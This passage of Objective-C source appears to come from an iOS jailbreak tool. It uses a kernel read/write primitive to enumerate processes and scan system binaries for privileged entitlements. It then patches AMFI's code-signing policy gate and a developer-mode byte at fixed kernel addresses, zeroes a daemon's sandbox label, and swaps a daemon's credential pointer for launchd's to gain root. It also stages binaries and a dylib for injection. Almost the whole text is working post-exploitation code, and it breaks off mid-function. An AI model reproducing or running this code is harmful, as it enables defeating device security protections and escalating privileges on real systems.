                 (unsigned long)issued.count, failure ?: @"none");
            NSArray<NSString *> *keys = [issued.allKeys
                sortedArrayUsingSelector:@selector(compare:)];
            for (NSString *key in keys) {
                int64_t handle = sandbox_extension_consume(
                    issued[key].UTF8String);
                PLog(@"consume[%@] -> %lld (%s)", key, handle,
                     handle >= 0 ? "ok" : strerror(errno));
            }
            krw_deinit();
            PLog(@"-- retry spawns after executable tokens --");
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
            TrySpawn(@"/bin/ps");
            TrySpawn(@"/usr/bin/meminfo");
        }

        for (NSString *tag in @[@"tool"]) {
            NSString *path = [NSString stringWithFormat:@"/private/var/mobile/.jbtool_%@", tag];
            PLog(@"marker %@ exists=%d", tag,
                 [[NSFileManager defaultManager] fileExistsAtPath:path]);
        }
        PLog(@"exec probe done");
        SaveStatus(@"DONE exec probe");
    }
}


static void RunCensusProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB CENSUS START pid=%d uid=%d", getpid(), getuid());
        if (!EnsureKRW()) {
            SaveStatus(@"FAIL census krw");
            return;
        }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;
        uint64_t head = 0;
        if (!KReadPtr(gExecLayout.allproc + info.kernelSlide, &head)) {
            PLog(@"allproc read failed");
            return;
        }

        // Discover p_comm offset from our own proc image.
        const char *wantName = NSProcessInfo.processInfo.processName.UTF8String;
        uint64_t selfProc = 0, proc = head;
        unsigned walked = 0;
        for (; proc && walked < 4096; ++walked) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == getpid()) { selfProc = proc; break; }
            proc = next;
        }
        uint32_t commOffset = 0;
        if (selfProc) {
            uint8_t buf[0x500];
            if (KRead(selfProc + 0x300, buf, sizeof buf)) {
                size_t wantLen = strlen(wantName);
                for (size_t i = 0; i + wantLen < sizeof buf; ++i) {
                    if (!memcmp(buf + i, wantName, wantLen) &&
                        buf[i + wantLen] == 0) {
                        commOffset = 0x300 + (uint32_t)i;
                        break;
                    }
                }
            }
        }
        PLog(@"self=%#llx commOffset=%#x (%s)", selfProc, commOffset, wantName);

        NSArray<NSString *> *states = @[@"SIDL", @"ZOMB", @"RUN", @"SSTOP"];
        NSMutableString *out = [NSMutableString string];
        unsigned count = 0, rootCount = 0, noSandboxCount = 0;
        unsigned rootNoSandbox = 0;
        proc = head;
        while (proc && count < 4096) {
            uint64_t next = 0, ro = 0, cred = 0, label = 0, sandbox = 0;
            int32_t pid = -1, uid = -1, state = -1;
            char comm[17] = {0};
            if (!KReadPtr(proc, &next)) break;
            KRead(proc + gExecLayout.procPidOffset, &pid, 4);
            if (commOffset) KRead(proc + commOffset, comm, 16);
            if (KReadPtr(proc + gExecLayout.procROOffset, &ro)) {
                if (KReadPtr(ro + gExecLayout.procROCredOffset, &cred)) {
                    KRead(cred + 0x18, &uid, 4);
                    if (KReadPtr(cred + gExecLayout.credLabelOffset, &label)) {
                        KReadPtr(label + gExecLayout.labelSandboxOffset,
                                 &sandbox);
                    }
                }
            }
            for (int i = 0; i < 16; ++i) {
                if (comm[i] && (comm[i] < 0x20 || comm[i] > 0x7e)) {
                    comm[i] = '?';
                }
            }
            [out appendFormat:@"pid=%d ppid? uid=%d sandbox=%#llx %.16s\n",
                pid, uid, sandbox, comm];
            if (uid == 0) {
                ++rootCount;
                if (sandbox == 0) ++rootNoSandbox;
            }
            if (sandbox == 0) ++noSandboxCount;
            ++count;
            if (count % 128 == 0) PLog(@"census %u...", count);
            proc = next;
        }
        [out writeToFile:DocumentsPath(@"census.txt") atomically:YES
                 encoding:NSUTF8StringEncoding error:nil];
        PLog(@"census done: %u procs, uid0=%u, noSandbox=%u, uid0+noSandbox=%u",
             count, rootCount, noSandboxCount, rootNoSandbox);
        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE census");
    }
}



#include <mach-o/loader.h>
#include <mach-o/fat.h>
#include <arpa/inet.h>
#include <setjmp.h>
#include <signal.h>
static sigjmp_buf g_f86jb;
static volatile sig_atomic_t g_f86segv = 0;
static volatile sig_atomic_t g_f86jb_ok = 0;
static void F86SegvHandler(int sig) {
    (void)sig; g_f86segv = 1;
    if (g_f86jb_ok) siglongjmp(g_f86jb, 1);
    const char m[] = "F86 unhandled SIGSEGV\n";
    (void)!write(2, m, sizeof m - 1);
    _exit(77);
}
static int gEntFiles=0, gEntOpenOk=0, gEntMacho=0, gEntCS=0;
static void ScanEntitlementsInFile(NSString *path, int depth, NSMutableString *out)
{
    (void)depth;
    gEntFiles++;
    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    if (fd < 0) return;
    gEntOpenOk++;
    uint8_t hdr[0x8000];
    ssize_t hn = pread(fd, hdr, sizeof hdr, 0);
    if (hn < 32) { close(fd); return; }
    const uint8_t *p = hdr;
    uint32_t magic = *(const uint32_t *)p;
    if (magic == 0xcafebabe || magic == 0xbebafeca) {
        const struct fat_header *fh = (const struct fat_header *)p;
        uint32_t nfat = ntohl(fh->nfat_arch);
        uint64_t sliceOff = 0;
        for (uint32_t i = 0; i < nfat && i < 16 && 8 + (i+1)*20 <= hn; ++i) {
            const uint8_t *fa = p + 8 + i*20;
            uint32_t cpu = ntohl(*(const uint32_t *)fa);
            uint32_t off = ntohl(*(const uint32_t *)(fa+8));
            if (cpu == 0x0100000c) { sliceOff = off; break; }
        }
        if (!sliceOff || sliceOff + sizeof hdr > 64*1024*1024ULL) { close(fd); return; }
        uint8_t *sub = malloc(sizeof hdr);
        ssize_t n2 = pread(fd, sub, sizeof hdr, (off_t)sliceOff);
        memcpy(hdr, sub, n2 > 0 ? (size_t)n2 : 0); free(sub);
        if (n2 < 32 || *(const uint32_t *)hdr != 0xfeedfacf) { close(fd); return; }
        magic = 0xfeedfacf;
    }
    if (magic != 0xfeedfacf) { close(fd); return; }
    gEntMacho++;
    uint32_t ncmds = *(const uint32_t *)(hdr + 16);
    size_t lcOff = 32;
    uint64_t csOff = 0, csSize = 0;
    for (uint32_t i = 0; i < ncmds && i < 256 && lcOff + 8 <= (size_t)hn; ++i) {
        uint32_t cmd = *(const uint32_t *)(hdr + lcOff);
        uint32_t cmdsize = *(const uint32_t *)(hdr + lcOff + 4);
        if (cmdsize < 8 || lcOff + cmdsize > (size_t)hn) break;
        if (cmd == LC_CODE_SIGNATURE) {
            csOff = *(const uint32_t *)(hdr + lcOff + 8);
            csSize = *(const uint32_t *)(hdr + lcOff + 12);
        }
        lcOff += cmdsize;
    }
    if (!csOff || csSize < 12 || csSize > 4*1024*1024) { close(fd); return; }
    uint8_t *cs = malloc(csSize);
    ssize_t rn = pread(fd, cs, csSize, (off_t)csOff);
    close(fd);
    if (rn < 12) { free(cs); return; }
    if (ntohl(*(const uint32_t *)cs) != 0xfade0cc0) { free(cs); return; }
    gEntCS++;
    uint32_t count = ntohl(*(const uint32_t *)(cs + 8));
    if (count > 128) { free(cs); return; }
    static const char *ckeys[] = {
        "get-task-allow", "allow-jit", "allow-unsigned-executable-memory",
        "disable-library-validation", "task_for_pid-allow",
        "com.apple.system-task-ports", "platform-application",
        "can-load-trust-cache", "can-execute-cdhash", "private.cs.",
        "launch-types", "platform-identifier", "application-identifier", NULL
    };
    NSMutableString *found = [NSMutableString string];
    for (uint32_t i = 0; i < count && (uint64_t)(12 + i * 8 + 8) <= (uint64_t)csSize; ++i) {
        const uint8_t *idx = cs + 12 + i * 8;
        uint32_t type = ntohl(*(const uint32_t *)idx);
        uint32_t off = ntohl(*(const uint32_t *)(idx + 4));
        if ((type == 0 || type == 7) && (uint64_t)off + 8 <= (uint64_t)csSize) {
            const uint8_t *b = cs + off;
            uint32_t len = ntohl(*(const uint32_t *)(b + 4));
            if (len >= 8 && (uint64_t)off + (uint64_t)len <= (uint64_t)csSize && len < 1024*1024) {
                const uint8_t *payload = b + 8;
                size_t plen = len - 8;
                for (int k = 0; ckeys[k]; ++k) {
                    size_t kl = strlen(ckeys[k]);
                    const uint8_t *hit = memmem(payload, plen, ckeys[k], kl);
                    if (hit) {
                        // append key and up to 6 bytes after it
                        char hexbuf[16] = {0};
                        size_t avail = (size_t)(payload + plen - hit);
                        size_t nh = avail > kl + 6 ? 6 : (avail > kl ? avail - kl : 0);
                        for (size_t z = 0; z < nh; ++z) snprintf(hexbuf + z*2, 3, "%02x", hit[kl+z]);
                        [found appendFormat:@"%s[%s] ", ckeys[k], hexbuf];
                    }
                }
            }
        }
    }
    free(cs);
    if (!found.length) return;
    [out appendFormat:@"%@ => %@\n", path, found];
}

static void ScanDirRecursive(NSString *dir, int depth, NSMutableString *out)
{
    if (depth > 3) return;
    NSArray<NSString *> *items = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:nil];
    if (items.count > 3000) return;
    for (NSString *name in items) {
        NSString *p = [dir stringByAppendingPathComponent:name];
        struct stat st;
        if (lstat(p.fileSystemRepresentation, &st) != 0) continue;
        if (S_ISLNK(st.st_mode)) continue;
        if (S_ISDIR(st.st_mode)) {
            if (depth >= 2 && ([name hasSuffix:@".framework"] || [name hasSuffix:@".mlmodelc"])) continue;
            ScanDirRecursive(p, depth + 1, out);
        } else if (S_ISREG(st.st_mode) && (st.st_mode & 0111)) {
            ScanEntitlementsInFile(p, depth, out);
        }
    }
}

static void RunEntScan(void)
{
    @autoreleasepool {
        EnsureSandboxTokens();
        int tfd = open("/sbin/mount", O_RDONLY);
        uint32_t mg = 0; ssize_t pr = tfd >= 0 ? pread(tfd, &mg, 4, 0) : -1;
        PLog(@"diag open /sbin/mount fd=%d pread=%zd magic=%#x errno=%d", tfd, pr, mg, errno);
        if (tfd >= 0) close(tfd);
        PLog(@"== ENT SCAN START tokensAccessible=%d", SandboxAccessible());
        // Dump last Demo crash report stack for diagnosis.
        NSString *crDir = @"/private/var/mobile/Library/Logs/CrashReporter";
        NSArray<NSString *> *crItems = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:crDir error:nil];
        NSString *best = nil; NSDate *bestDate = nil;
        for (NSString *n in crItems) {
            if ([n hasPrefix:@"Demo-"] && [n hasSuffix:@".ips"]) {
                NSDictionary *at = [NSFileManager.defaultManager attributesOfItemAtPath:[crDir stringByAppendingPathComponent:n] error:nil];
                NSDate *md = at[NSFileModificationDate];
                if (!bestDate || [md compare:bestDate] == NSOrderedDescending) { best = [crDir stringByAppendingPathComponent:n]; bestDate = md; }
            }
        }
        if (best) {
            NSString *txt = [NSString stringWithContentsOfFile:best encoding:NSUTF8StringEncoding error:nil];
            NSArray<NSString *> *ls = [txt componentsSeparatedByString:@"\n"];
            if (ls.count > 1) {
                NSString *joined = [[ls subarrayWithRange:NSMakeRange(1, ls.count - 1)] componentsJoinedByString:@"\n"];
                NSData *jd = [joined dataUsingEncoding:NSUTF8StringEncoding];
                NSDictionary *j = [NSJSONSerialization JSONObjectWithData:jd options:0 error:nil];
                PLog(@"CRASH FILE %@ term=%@", [best lastPathComponent], [j objectForKey:@"termination"]);
                NSArray *th = [j objectForKey:@"threads"]; NSArray *imgs = [j objectForKey:@"usedImages"];
                NSUInteger ft = [[j objectForKey:@"faultingThread"] unsignedIntegerValue];
                if (ft < [th count]) {
                    NSArray *fr = [[th objectAtIndex:ft] objectForKey:@"frames"];
                    for (NSDictionary *f in fr) {
                        NSUInteger ii = [[f objectForKey:@"imageIndex"] unsignedIntegerValue];
                        NSString *iname = ii < [imgs count] ? [[imgs objectAtIndex:ii] objectForKey:@"name"] : @"?";
                        id sym = [f objectForKey:@"symbol"] ?: @"";
                        PLog(@"  FRAME %@ + %@ sym=%@", iname, [f objectForKey:@"imageOffset"], sym);
                    }
                }
            }
        }
        NSMutableString *out = [NSMutableString string];
        ScanDirRecursive(@"/sbin", 0, out);
        ScanDirRecursive(@"/bin", 0, out);
        ScanDirRecursive(@"/usr/sbin", 0, out);
        ScanDirRecursive(@"/usr/bin", 0, out);
        ScanDirRecursive(@"/usr/libexec", 0, out);
        ScanDirRecursive(@"/System/Developer", 0, out);
        [out writeToFile:DocumentsPath(@"ent_scan.txt") atomically:YES encoding:NSUTF8StringEncoding error:nil];
        // Also print concise summary lines (only paths, found list already printed to file)
        NSArray<NSString *> *lines = [out componentsSeparatedByString:@"\n"];
        for (NSString *l in lines) {
            if ([l containsString:@"allow-jit"] || [l containsString:@"disable-library-validation"] ||
                [l containsString:@"allow-unsigned"] || [l containsString:@"can-load-trust-cache"] ||
                [l containsString:@"task_for_pid-allow"] || [l containsString:@"system-task-ports"] ||
                [l containsString:@"/System/Developer/"]) {
                PLog(@"ENTHIT %@", l);
            }
        }
        int total = 0;
        for (NSString *l in lines) if ([l containsString:@"get-task-allow"]) total++;
        PLog(@"== ENT SCAN DONE files=%d openOk=%d macho=%d cs=%d fileLen=%lu", gEntFiles, gEntOpenOk, gEntMacho, gEntCS, (unsigned long)out.length);
        SaveStatus([NSString stringWithFormat:@"DONE entscan gta=%d", total]);
    }
}


static void ScanKernelAmfiLogs(void)
{
    KRWInfo info = krw_info();
    if (!info.kernelSlide) return;
    uint64_t dataBase = UINT64_C(0xfffffe000b718000) + info.kernelSlide;
    size_t total = 0x30c000;
    size_t chunk = 0x8000;
    uint8_t *buf = malloc(chunk + 256);
    if (!buf) return;
    NSMutableString *found = [NSMutableString string];
    int hits = 0;
    BOOL sess = krw_kread_bulk_session_begin() == KRWStatusOK;
    for (size_t off = 0; off < total; off += chunk) {
        memset(buf, 0, chunk + 256);
        int st = krw_kreadbuf(dataBase + off, buf, chunk);
        if (st != KRWStatusOK) continue;
        // scan for "AMFI:" or "jbtool-gta" or "signature validation"
        for (size_t i = 0; i + 5 < chunk; ++i) {
            if (memcmp(buf + i, "AMFI:", 5) == 0) {
                // extend left back up to 64 bytes to include leading quote if any (keep simple)
                size_t end = i;
                while (end < chunk && buf[end] != 0 && end - i < 240) end++;
                if (end < chunk && end - i > 8) {
                    NSString *s = [[NSString alloc] initWithBytes:buf + i length:end - i encoding:NSUTF8StringEncoding];
                    if (s && ![found containsString:s]) {
                        [found appendFormat:@"%@\n", s];
                        hits++;
                    }
                }
                i = end;
            }
        }
    }
    if (sess) krw_kread_bulk_session_end();
    free(buf);
    PLog(@"KLOG scan done amfiHits=%d (slid base=0x%llx)", hits, dataBase);
    // Print lines mentioning interesting keywords (last 80 or filtered)
    NSArray<NSString *> *lines = [found componentsSeparatedByString:@"\n"];
    NSMutableArray<NSString *> *interesting = [NSMutableArray array];
    for (NSString *l in lines) {
        if ([l containsString:@"jbtool"] || [l containsString:@"CT policy"] ||
            [l containsString:@"signature"] || [l containsString:@"Launch"] ||
            [l containsString:@"profile"] || [l containsString:@"policy"] ||
            [l containsString:@"validation"] || [l containsString:@"developer"] ||
            [l containsString:@"invalid"] || [l containsString:@"constraint"]) {
            [interesting addObject:l];
        }
    }
    NSUInteger start = interesting.count > 70 ? interesting.count - 70 : 0;
    for (NSUInteger i = start; i < interesting.count; ++i) {
        PLog(@"AMFILOG %@", interesting[i]);
    }
    [found writeToFile:DocumentsPath(@"amfi_klog.txt") atomically:YES encoding:NSUTF8StringEncoding error:nil];
}


// Toggle AMFI's kernel-side policy gate (amfi-only-platform-code negated).
// 0xfffffe000812e7b1 lives in AMFI __DATA_CONST:
//   init: probe amfi-only-platform-code DT prop, store (value==0) here.
//   gate (0xfffffe00092367e0): ldrb w8,[x19,#0x7b1]; tbz w8,#0 -> reject.
// 0xfffffe000812e7bc = developer/research mode byte (also useful).
static void ToggleAmfiPolicyGate(void)
{
    KRWInfo info = krw_info();
    if (!info.kernelSlide) { PLog(@"AMFI GATE no slide"); return; }
    uint64_t gateAddr = UINT64_C(0xfffffe000812e7b1) + info.kernelSlide;
    uint64_t devModeAddr = UINT64_C(0xfffffe000812e7bc) + info.kernelSlide;
    uint64_t gateWord = 0, devWord = 0;
    int r1 = krw_kreadbuf(gateAddr & ~7ULL, &gateWord, 8);
    int r2 = krw_kreadbuf(devModeAddr & ~7ULL, &devWord, 8);
    unsigned shift = (unsigned)(gateAddr & 7) * 8;
    unsigned dshift = (unsigned)(devModeAddr & 7) * 8;
    uint8_t gateByte = (uint8_t)((gateWord >> shift) & 0xff);
    uint8_t devByte = (uint8_t)((devWord >> dshift) & 0xff);
    PLog(@"AMFI GATE read rc=%d/%d addr=0x%llx byte=0x%02x (word=0x%llx) devByte=0x%02x",
         r1, r2, gateAddr, gateByte, gateWord, devByte);
    if (gateByte == 1) {
        PLog(@"AMFI GATE already 1");
        return;
    }
    // patch only the one byte in the aligned qword
    uint64_t newWord = (gateWord & ~(0xffULL << shift)) | (1ULL << shift);
    int w = krw_kwrite64_exact(gateAddr & ~7ULL, newWord);
    PLog(@"AMFI GATE write exact rc=%d newWord=0x%llx", w, newWord);
    if (w != KRWStatusOK) {
        uint8_t one = 1;
        w = krw_kwritebuf(gateAddr, &one, 1);
        PLog(@"AMFI GATE write byte fallback rc=%d", w);
    }
    uint64_t verifyWord = 0;
    krw_kreadbuf(gateAddr & ~7ULL, &verifyWord, 8);
    PLog(@"AMFI GATE verify word=0x%llx byte=0x%02x",
         verifyWord, (unsigned)((verifyWord >> shift) & 0xff));
    if (devByte == 0) {
        uint64_t newDevWord = (devWord & ~(0xffULL << dshift)) | (1ULL << dshift);
        int wd = krw_kwrite64_exact(devModeAddr & ~7ULL, newDevWord);
        uint64_t vd = 0; krw_kreadbuf(devModeAddr & ~7ULL, &vd, 8);
        PLog(@"AMFI GATE devMode write rc=%d -> word=0x%llx byte=0x%02x",
             wd, vd, (unsigned)((vd >> dshift) & 0xff));
    }
}

static void CheckRootOpsResult(void)
{
    NSArray<NSString *> *fixed = @[@"/private/var/jb",
                             @"/private/var/jb/jbtool",
                             @"/private/var/jb/libjbtool.dylib",
                             @"/private/var/jb/.rootok",
                             @"/private/var/jb/mount.txt",
                             @"/private/var/jb/dylib.txt"];
    for (NSString *path in fixed) {
        struct stat st;
        if (stat(path.fileSystemRepresentation, &st) == 0) {
            PLog(@"check %@: exists mode=%#o uid=%u size=%lld", path,
                 st.st_mode & 07777, st.st_uid, (long long)st.st_size);
            if (S_ISREG(st.st_mode) && st.st_size < 32768) {
                NSString *text = [NSString stringWithContentsOfFile:path
                                                           encoding:NSUTF8StringEncoding error:nil];
                PLog(@"content %@ >>>\n%@\n<<< end", path.lastPathComponent, text);
            }
        } else {
            PLog(@"check %@: missing errno=%d", path, errno);
        }
    }
    NSArray<NSString *> *items = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:@"/private/var/mobile" error:nil];
    for (NSString *name in items) {
        if ([name hasPrefix:@".jbtool_"]) {
            NSString *p = [@"/private/var/mobile" stringByAppendingPathComponent:name];
            NSString *t = [NSString stringWithContentsOfFile:p encoding:NSUTF8StringEncoding error:nil];
            PLog(@"MARKER %@ = %s", name, t.UTF8String ?: "?");
        }
    }
}

static void RunRemoteProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB REMOTE PROBE START pid=%d args=%@", getpid(),
             NSProcessInfo.processInfo.arguments);
        EnsureSandboxTokens();
        // Pre-stage executable helper in mobile-owned /private/var/jb so the
        // root daemon only needs posix_spawn (no chmod on bundle container).
        NSString *jbDir = @"/private/var/jb";
        mkdir(jbDir.fileSystemRepresentation, 0755);
        NSString *src = [NSBundle.mainBundle.bundlePath
            stringByAppendingPathComponent:@"jbtool-dev"];
        NSString *dst = [jbDir stringByAppendingPathComponent:@"jbtool"];
        NSData *binData = [NSData dataWithContentsOfFile:src];
        BOOL wrote = binData && [binData writeToFile:dst atomically:YES];
        chmod(dst.fileSystemRepresentation, 0755);
        struct stat dstSt;
        int stRc = stat(dst.fileSystemRepresentation, &dstSt);
        PLog(@"prestage jbtool wrote=%d srcLen=%llu stRc=%d mode=%#o uid=%u size=%lld errno=%d",
             wrote, (unsigned long long)binData.length, stRc,
             stRc == 0 ? dstSt.st_mode & 07777 : 0,
             stRc == 0 ? dstSt.st_uid : 0,
             stRc == 0 ? (long long)dstSt.st_size : -1, errno);
        // Pre-stage dylib for DYLD_INSERT_LIBRARIES probe.
        NSString *jbDir2 = @"/private/var/jb";
        NSString *srcDy = [NSBundle.mainBundle.bundlePath
            stringByAppendingPathComponent:@"libjbtool.dylib"];
        NSString *dstDy = [jbDir2 stringByAppendingPathComponent:@"libjbtool.dylib"];
        NSData *dyData = [NSData dataWithContentsOfFile:srcDy];
        [dyData writeToFile:dstDy atomically:YES];
        chmod(dstDy.fileSystemRepresentation, 0755);
        PLog(@"prestage libjbtool.dylib len=%llu", (unsigned long long)dyData.length);
        NSString *srcGta = [NSBundle.mainBundle.bundlePath
            stringByAppendingPathComponent:@"jbtool-gta"];
        NSString *dstGta = [@"/private/var/jb" stringByAppendingPathComponent:@"jbtool-gta"];
        NSData *gtaData = [NSData dataWithContentsOfFile:srcGta];
        [gtaData writeToFile:dstGta atomically:YES];
        chmod(dstGta.fileSystemRepresentation, 0755);
        PLog(@"prestage jbtool-gta len=%llu", (unsigned long long)gtaData.length);

        // Stage profile-signed standalone variants and sibling embedded.mobileprovision.
        {
            NSString *bp = NSBundle.mainBundle.bundlePath;
            NSString *devProfSrc = [bp stringByAppendingPathComponent:@"dev-embedded.mobileprovision"];
            NSString *profSrc = [[NSFileManager defaultManager] fileExistsAtPath:devProfSrc] ? devProfSrc : [bp stringByAppendingPathComponent:@"embedded.mobileprovision"];
            NSData *profData = [NSData dataWithContentsOfFile:profSrc];
            BOOL pw = [profData writeToFile:@"/private/var/jb/embedded.mobileprovision" atomically:YES];
            chmod("/private/var/jb/embedded.mobileprovision", 0644);
            NSArray *pairs = @[@[@"t_id", @"t_id"], @[@"t_full", @"t_full"], @[@"t_gta", @"t_gta"]];
            for (NSArray *pr in pairs) {
                NSString *src = [bp stringByAppendingPathComponent:pr[0]];
                NSString *dst = [@"/private/var/jb" stringByAppendingPathComponent:pr[1]];
                NSData *d = [NSData dataWithContentsOfFile:src];
                BOOL w = [d writeToFile:dst atomically:YES];
                chmod(dst.fileSystemRepresentation, 0755);
                PLog(@"prestage variant %@ len=%llu wrote=%d", pr[1], (unsigned long long)d.length, w);
            }
            PLog(@"prestage embedded.mobileprovision len=%llu wrote=%d", (unsigned long long)profData.length, pw);
        }
        if (!EnsureKRW()) {
            SaveStatus(@"FAIL remote probe krw");
            return;
        }
        // Flip AMFI kernel-side policy gate BEFORE attaching so the root
        // daemon's posix_spawn of our signed binary can be re-tested live.
        ToggleAmfiPolicyGate();
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--rc-clear-sbx"]) {
            KRWInfo info = krw_info();
            uint64_t head = 0;
            const char *wantName = "dtdeviceinfod";
            NSUInteger ti = [NSProcessInfo.processInfo.arguments indexOfObject:@"--rc-target-name"];
            if (ti != NSNotFound && ti + 1 < NSProcessInfo.processInfo.arguments.count)
                wantName = [NSProcessInfo.processInfo.arguments[ti+1] fileSystemRepresentation];
            if (krw_kread_bulk_session_begin() == KRWStatusOK) {
                KReadPtr(gExecLayout.allproc + info.kernelSlide, &head);
                uint64_t p = head;
                for (int i = 0; p && i < 2048; ++i) {
                    int32_t pid = -1;
                    uint64_t next = 0, ro = 0, cred = 0;
                    if (!KReadPtr(p, &next) || !KRead(p + gExecLayout.procPidOffset, &pid, 4)) break;
                    // check p_comm (search 0x180..0x480) or match by PID 1 / name
                    BOOL nameMatch = NO;
                    uint8_t blk[0x300];
                    if (KRead(p + 0x180, blk, sizeof blk)) {
                        for (size_t q = 0; q + strlen(wantName) < sizeof blk; q++) {
                            if (memcmp(blk + q, wantName, strlen(wantName)) == 0) { nameMatch = YES; break; }
                        }
                    }
                    if (nameMatch && KReadPtr(p + gExecLayout.procROOffset, &ro) && ro &&
                        KReadPtr(ro + gExecLayout.procROCredOffset, &cred) && cred) {
                        uint64_t rawLbl = 0; KReadPtr(cred + gExecLayout.credLabelOffset, &rawLbl);
                        uint64_t lbl = Strip(rawLbl);
                        uint64_t sbxSlot = lbl + gExecLayout.labelSandboxOffset;
                        uint64_t sbxVal = 0; KReadPtr(sbxSlot, &sbxVal);
                        PLog(@"clear-sbx found target proc=%#llx pid=%d cred=%#llx lbl=%#llx sbxSlot=%#llx sbxVal=%#llx",
                             p, pid, cred, lbl, sbxSlot, sbxVal);
                        if (lbl && sbxVal) {
                            int wrc = krw_kwrite64_observed(sbxSlot, 0);
                            uint64_t rb = 0; KReadPtr(sbxSlot, &rb);
                            PLog(@"clear-sbx write rc=%d readback=%#llx (dtdeviceinfod sandbox cleared)", wrc, rb); NSLog(@"clear-sbx write rc=%d readback=%#llx", wrc, rb);
                        }
                    }
                    p = next;
                }
                krw_kread_bulk_session_end();
            } else {
                PLog(@"clear-sbx bulk session unavailable"); NSLog(@"clear-sbx bulk session unavailable");
            }
        }
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--rc-swap-ucred"]) {
            // Swap target daemon's p_ucred pointer to launchd's p_ucred in proc_ro
            // (kernel pointers in proc_ro are unpac'd; use observed store without transient zero).
            KRWInfo info = krw_info();
            uint64_t head = 0;
            uint64_t targetProc = 0, targetRO = 0, targetUcred = 0;
            uint64_t ldRO = 0, ldUcred = 0;
            const char *wantName = "dtdeviceinfod";
            NSUInteger ti = [NSProcessInfo.processInfo.arguments indexOfObject:@"--rc-target-name"];
            if (ti != NSNotFound && ti + 1 < NSProcessInfo.processInfo.arguments.count)
                wantName = [NSProcessInfo.processInfo.arguments[ti+1] fileSystemRepresentation];
            if (krw_kread_bulk_session_begin() == KRWStatusOK) {
                KReadPtr(gExecLayout.allproc + info.kernelSlide, &head);
                uint64_t p = head;
                for (int i = 0; p && i < 2048; ++i) {
                    int32_t pid = -1;
                    uint64_t next = 0, ro = 0, uc = 0;
                    if (!KReadPtr(p, &next) || !KRead(p + gExecLayout.procPidOffset, &pid, 4)) break;
                    if (KReadPtr(p + gExecLayout.procROOffset, &ro) && ro) {
                        KReadPtr(ro + gExecLayout.procROCredOffset, &uc);
                        if (pid == 1) { ldRO = ro; ldUcred = uc; }
                        // check name via proc name offset if available or read from p_comm (~0x200+?); match by pid from devicectl? use name scan
                        char pname[32] = {0};
                        for (uint32_t no = 0x180; no < 0x480; no += 16) {
                            char tmp[16];
                            if (!KRead(p + no, tmp, 16)) continue;
                            if (memcmp(tmp, wantName, strlen(wantName)) == 0) { targetProc = p; targetRO = ro; targetUcred = uc; break; }
                        }
                    }
                    if (targetRO && ldRO) break;
                    p = next;
                }
                PLog(@"ucred swap lookup targetProc=%#llx targetUcred=%#llx ldRO=%#llx ldUcred=%#llx",
                     targetProc, targetUcred, ldRO, ldUcred);
                if (targetRO && ldUcred) {
                    uint64_t slot = targetRO + gExecLayout.procROCredOffset;
                    int wrc = krw_kwrite64_observed(slot, ldUcred);
                    uint64_t rb = 0; KReadPtr(slot, &rb);
                    PLog(@"ucred swap write rc=%d readback=%#llx (wanted %#llx)", wrc, rb, ldUcred);
                }
                krw_kread_bulk_session_end();
            } else {
                PLog(@"ucred swap bulk session unavailable");
            }
        }
        RCDuoWorkerIOPrepareLocalToken();
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            RCDuoWorkerIOServer();
        });

        RCDuoWorkerIO io = {.fd = -1};
        NSError *error = nil;
        BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
        PLog(@"worker connect=%d error=%@", connected, error);
        BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
        PLog(@"worker attach=%d error=%@", attached, error);

        pid_t remotePID = -1;
        BOOL passed = NO;
        if (attached) {
            passed = krw_duo_remotecall_getpid(&remotePID,
                ^(NSString *line) { PLog(@"%@", line); }, &error);
        }
        PLog(@"remote getpid passed=%d remotePID=%d error=%@", passed,
             remotePID, error);
        if (attached) krw_duo_detach_worker_io();
        if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
            RCDuoWorkerIOQuiesce(&io, NULL);
            RCDuoWorkerIOClose(&io);
        }
        CheckRootOpsResult();
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--rc-dp2"]) {
            NSString *rep = [NSString stringWithContentsOfFile:@"/private/var/jb/dp_report.txt" encoding:NSUTF8StringEncoding error:nil];
            PLog(@"DP_REPORT_BEGIN\n%@\nDP_REPORT_END", rep ?: @"(unreadable)");
            NSData *stD = [NSData dataWithContentsOfFile:@"/private/var/jb/dp_st.bin"];
            NSMutableString *hx = [NSMutableString string];
            if (stD) {
                const uint32_t *p32 = (const uint32_t *)stD.bytes;
                for (NSUInteger i = 0; i + 4 <= stD.length; i += 4) {
                uint32_t st = p32[i/4];
                unsigned sig = st & 0x7f;
                if (sig == 0) [hx appendFormat:@"[0x%04x exit=%u] ", st, (st >> 8) & 0xff];
                else if (sig != 0x7f) [hx appendFormat:@"[0x%04x term_signal=%u] ", st, sig];
                else [hx appendFormat:@"[0x%04x stopped sig=%u] ", st, (st >> 8) & 0xff];
            }
            }
            PLog(@"DP_ST_HEX len=%lu %@", (unsigned long)stD.length, hx);
        }
        ScanKernelAmfiLogs();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(passed ? @"DONE remote probe PASS" : @"FAIL remote probe");
    }
}


static void RunCredSwapProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB CRED-SWAP PROBE START pid=%d uid=%d", getpid(), getuid());
        if (!EnsureKRW()) { SaveStatus(@"FAIL credswap krw"); return; }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;

